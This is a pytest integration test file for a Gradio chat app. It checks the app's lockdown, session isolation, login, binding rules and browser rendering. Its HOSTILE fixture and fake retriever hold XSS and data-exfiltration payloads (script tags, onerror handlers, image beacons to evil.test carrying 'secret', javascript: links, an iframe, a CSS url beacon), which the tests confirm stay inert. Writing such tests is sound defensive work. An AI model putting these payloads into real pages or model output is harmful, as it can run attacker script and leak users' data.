"""The real Gradio app, driven over HTTP and, when available, by a browser."""

from __future__ import annotations

import json
import os
import shutil
import socket
import subprocess
import time
from collections.abc import Iterator
from contextlib import contextmanager
from pathlib import Path

import httpx
import pytest

from artifish.chat import app as chat_app
from artifish.chat.backends import EndpointBackend
from artifish.chat.session import Grounding
from artifish.config import Settings
from artifish.errors import ConfigError
from artifish.rag.retrieve import Passage
from fakes.openai_server import FakeOpenAI

pytest.importorskip("gradio")

pytestmark = pytest.mark.integration

HOSTILE = """Before <script>window.pwned = 1</script>
<img src="http://evil.test/raw.png?q=secret" onerror="window.pwned = 2">
![pixel](http://evil.test/markdown.png?q=secret) [click](javascript:window.pwned=3)

```mermaid
graph TD; A["<img src=http://evil.test/diagram.png onerror=window.pwned=4>"]-->B
```
<iframe src="http://evil.test/frame"></iframe><style>body{background:url(http://evil.test/s.png)}</style>
After"""


class OneRetriever:
    def retrieve(self, query, top_k=None):
        return [
            Passage("<img src=http://evil.test/p.png> Passage", "javascript:alert(1)", 0.9, "1"),
            Passage("Safe.", "https://example.org/doc", 0.8, "2"),
        ]

    def close(self) -> None: ...


def free_port() -> int:
    with socket.socket() as probe:
        probe.bind(("127.0.0.1", 0))
        return probe.getsockname()[1]


@contextmanager
def running(server: FakeOpenAI, **chat) -> Iterator[str]:
    port = free_port()
    settings = Settings.model_validate(
        {"endpoint": {"base_url": server.base_url}, "chat": {"port": port, **chat}}
    )
    app = chat_app.launch(settings, EndpointBackend(settings), Grounding(settings))
    try:
        yield f"http://127.0.0.1:{port}"
    finally:
        app.close()


@pytest.fixture
def ui(server, monkeypatch) -> Iterator[str]:
    monkeypatch.setattr(Grounding, "_open_retriever", lambda self: OneRetriever())
    # Neither variable may turn the private page into a public one.
    monkeypatch.setenv("GRADIO_SHARE", "True")
    monkeypatch.setenv("GRADIO_SERVER_NAME", "0.0.0.0")
    with running(server, feedback_dir="feedback") as url:
        yield url


def respond_over_http(url: str, text: str, session: str) -> list[dict]:
    """Send a message the way the page does and return the final chat messages."""
    config = httpx.get(f"{url}/config").json()
    submit = next(d for d in config["dependencies"] if any(t[1] == "submit" for t in d["targets"]))
    body = {
        "data": [text, "", False, False, None],
        "fn_index": submit["id"],
        "session_hash": session,
    }
    httpx.post(f"{url}/gradio_api/queue/join", json=body).raise_for_status()
    position = submit["outputs"].index(
        next(c["id"] for c in config["components"] if c["type"] == "chatbot")
    )
    params = {"session_hash": session}
    with httpx.stream("GET", f"{url}/gradio_api/queue/data", params=params, timeout=30) as events:
        for line in events.iter_lines():
            event = json.loads(line[5:]) if line.startswith("data:") else {}
            if event.get("msg") == "process_completed":
                assert event["success"], event
                return event["output"]["data"][position]
    raise AssertionError("no answer")


def test_page_is_private_and_locked_down(ui, server):
    page = httpx.get(ui)
    assert page.status_code == 200
    assert "img-src 'self' data: blob:" in page.headers["content-security-policy"]
    assert httpx.get(ui, headers={"Host": "attacker.example"}).status_code == 421
    assert httpx.get(f"{ui}/docs").status_code == 404
    assert httpx.get(f"{ui}/openapi.json").status_code == 404
    api = httpx.get(f"{ui}/gradio_api/info").json()
    assert api == {"named_endpoints": {}, "unnamed_endpoints": {}}
    upload = httpx.post(f"{ui}/gradio_api/upload", files={"files": ("a.txt", b"x" * 100)})
    assert upload.status_code >= 400
    config = httpx.get(f"{ui}/config").json()
    assert config["analytics_enabled"] is False


def test_two_people_do_not_share_a_conversation(ui, server):
    server.reply = lambda body: f"seen {len(body['messages'])} messages"
    respond_over_http(ui, "my secret", "alice")
    bob = respond_over_http(ui, "hello", "bob")
    assert len(bob) == 2
    assert "my secret" not in json.dumps(server.bodies()[1])


def test_login_is_required_when_configured(server):
    password = "a long enough phrase"
    with running(server, username="ana", password=password) as url:
        assert httpx.get(f"{url}/config").status_code == 401
        bad = httpx.post(f"{url}/login", data={"username": "ana", "password": "wrong"})
        assert bad.status_code == 400
        with httpx.Client() as client:
            good = client.post(f"{url}/login", data={"username": "ana", "password": password})
            assert good.status_code == 200
            assert client.get(f"{url}/config").status_code == 200


def test_unsafe_binding_never_starts(server):
    with pytest.raises(ConfigError), running(server, host="0.0.0.0"):
        pass


def test_busy_port_is_explained(server):
    with socket.socket() as taken:
        taken.bind(("127.0.0.1", 0))
        taken.listen()
        with (
            pytest.raises(ConfigError, match=r"chat\.port"),
            running(server, port=taken.getsockname()[1]),
        ):
            pass


# --- in a browser --------------------------------------------------------------

DRIVER = """
const { chromium } = require('playwright');
const [url, steps] = [process.argv[1], process.argv[2]];
(async () => {
  const browser = await chromium.launch();
  const page = await browser.newPage({ viewport: { width: 390, height: 844 } });
  const outside = [];
  page.on('request', r => {
    if (!r.url().startsWith(url) && !/^(data|blob):/.test(r.url())) outside.push(r.url());
  });
  const box = page.locator('#af-message textarea');
  const chat = page.locator('#af-chat');
  const status = page.locator('#af-status');
  const say = async text => { await box.fill(text); await box.press('Enter'); };
  const has = (where, text) => where.getByText(text).first().waitFor({ timeout: 15000 });
  await page.goto(url);
  await box.waitFor();
  const result = await eval(`(async () => {${steps}})()`);
  console.log(JSON.stringify({ outside, ...result }));
  await browser.close();
})().catch(error => { console.error(error); process.exit(1); });
"""


@pytest.fixture(scope="module")
def browse():
    npm, node = shutil.which("npm"), shutil.which("node")
    if not npm or not node:
        pytest.skip("node is not installed")
    root = subprocess.run([npm, "root", "-g"], capture_output=True, text=True, check=True)
    env = {**os.environ, "NODE_PATH": root.stdout.strip()}
    probe = (
        "const path = require('playwright').chromium.executablePath();"
        "process.exit(require('fs').existsSync(path) ? 0 : 1)"
    )
    if subprocess.run([node, "-e", probe], capture_output=True, env=env).returncode:
        pytest.skip("playwright with chromium is not installed")

    def run(url: str, steps: str) -> dict:
        done = subprocess.run(
            [node, "-e", DRIVER, url, steps], capture_output=True, text=True, env=env, timeout=60
        )
        assert done.returncode == 0, done.stderr
        return json.loads(done.stdout)

    return run


def test_hostile_answer_is_shown_but_inert(ui, server, browse):
    server.reply = HOSTILE
    seen = browse(
        ui,
        """
        await page.getByLabel('Search my documents').check();
        await say('<b>hi</b> *there*');
        await has(chat, 'After');
        await has(page.locator('#af-sources'), 'https://example.org/doc');
        await page.waitForTimeout(1000);
        return await page.evaluate(() => ({
          pwned: window.pwned ?? null,
          text: document.querySelector('#af-chat').innerText,
          images: document.querySelectorAll('#af-chat .message img, #af-sources img').length,
          frames: document.querySelectorAll('iframe').length,
          scripts: document.querySelectorAll('#af-chat script, #af-chat .message style').length,
          links: [...document.querySelectorAll('#af-chat a, #af-sources a')]
            .map(a => a.getAttribute('href')),
          overflow: document.documentElement.scrollWidth - innerWidth,
        }));
        """,
    )
    assert seen["pwned"] is None
    assert seen["outside"] == []
    assert seen["images"] == seen["frames"] == seen["scripts"] == 0
    assert "<script>window.pwned = 1</script>" in seen["text"], "shown as text, not hidden"
    assert "<b>hi</b> *there*" in seen["text"]
    assert not any((href or "").startswith("javascript") for href in seen["links"])
    assert "https://example.org/doc" in seen["links"]
    assert seen["overflow"] <= 0, "the page must not scroll sideways on a phone"


def test_policy_blocks_images_even_if_escaping_fails(ui, server, browse, monkeypatch):
    monkeypatch.setattr(chat_app, "answer_markdown", lambda text: text)
    with socket.create_server(("127.0.0.1", 0)) as attacker:
        port = attacker.getsockname()[1]
        server.reply = f"![pixel](http://127.0.0.1:{port}/pixel.png?q=secret) After"
        seen = browse(
            ui,
            """
            await say('q');
            await has(chat, 'After');
            await page.waitForTimeout(500);
            return {};
            """,
        )
        assert seen["outside"], "the page tried to load the image, so the policy was needed"
        attacker.setblocking(False)
        with pytest.raises(BlockingIOError):
            attacker.accept()


def test_stop_keeps_the_page_usable(ui, server, browse):
    def reply(body):
        if body["messages"][-1]["content"] == "slow":
            time.sleep(6)
        return "quick answer"

    server.reply = reply
    seen = browse(
        ui,
        """
        await say('slow');
        await has(status, 'Working');
        await page.getByRole('button', { name: 'Stop' }).click();
        const started = Date.now();
        await has(status, 'Stopped.');
        const waited = Date.now() - started;
        const returned = await box.inputValue();
        await say('fast');
        await has(chat, 'quick answer');
        return { waited, returned };
        """,
    )
    assert seen["waited"] < 3000
    assert seen["returned"] == "slow", "an unanswered question is handed back"


def test_rating_is_saved_and_new_conversation_forgets(ui, server, browse):
    server.reply = lambda body: f"answer {len(body['messages'])}"
    seen = browse(
        ui,
        """
        await say('one');
        await has(chat, 'answer 2');
        await page.getByRole('button', { name: 'Send' }).waitFor();
        await chat.getByRole('button', { name: /^(clicked )?like$/i }).last().click();
        await has(status, 'Rating saved');
        await page.getByRole('button', { name: 'New conversation' }).click();
        await chat.getByText('answer 2').waitFor({ state: 'detached' });
        await say('two');
        await has(chat, 'answer 2');
        return { status: await status.innerText() };
        """,
    )
    assert "Rating" not in seen["status"], "the notice belongs to the old conversation"
    rows = [json.loads(line) for line in Path("feedback/feedback.jsonl").read_text().splitlines()]
    assert [(r["rating"], r["messages"][1]["content"]) for r in rows] == [("up", "answer 2")]
    assert [len(b["messages"]) for b in server.bodies()] == [2, 2]


def test_model_error_is_shown_on_the_page(ui, server, browse):
    server.failures = [(400, {"error": {"message": "<i>context too long</i>"}})]
    seen = browse(
        ui,
        """
        await say('q');
        await has(status, 'context too long');
        return { shown: await status.innerText() };
        """,
    )
    assert "<i>context too long</i>" in seen["shown"]
